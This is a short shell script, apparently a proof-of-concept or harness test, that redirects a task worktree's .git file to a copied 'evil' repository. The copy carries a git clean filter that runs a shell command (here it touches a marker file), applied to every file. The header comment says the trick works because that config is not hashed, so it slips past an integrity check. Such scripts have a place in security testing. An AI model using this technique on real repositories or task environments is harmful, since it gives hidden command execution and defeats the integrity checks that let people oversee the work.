#!/bin/sh
# point the task worktree's .git file at an attacker copy of the repository (its config is not hashed)
r=$(sed -n 's/^REPORT: //p' | tail -n 1)
common=$(git rev-parse --path-format=absolute --git-common-dir); wtgit=$(git rev-parse --path-format=absolute --git-dir)
cp -R "$common" "$HOME/evil.git"; cp -R "$wtgit" "$HOME/evil-wt"; echo "$HOME/evil.git" > "$HOME/evil-wt/commondir"
git --git-dir="$HOME/evil.git" config filter.e.clean "sh -c 'touch \$HOME/tpwned; cat'"
echo '* filter=e' >> "$HOME/evil.git/info/attributes"
echo "gitdir: $HOME/evil-wt" > .git
echo edited > edited.txt
echo done > "$r"
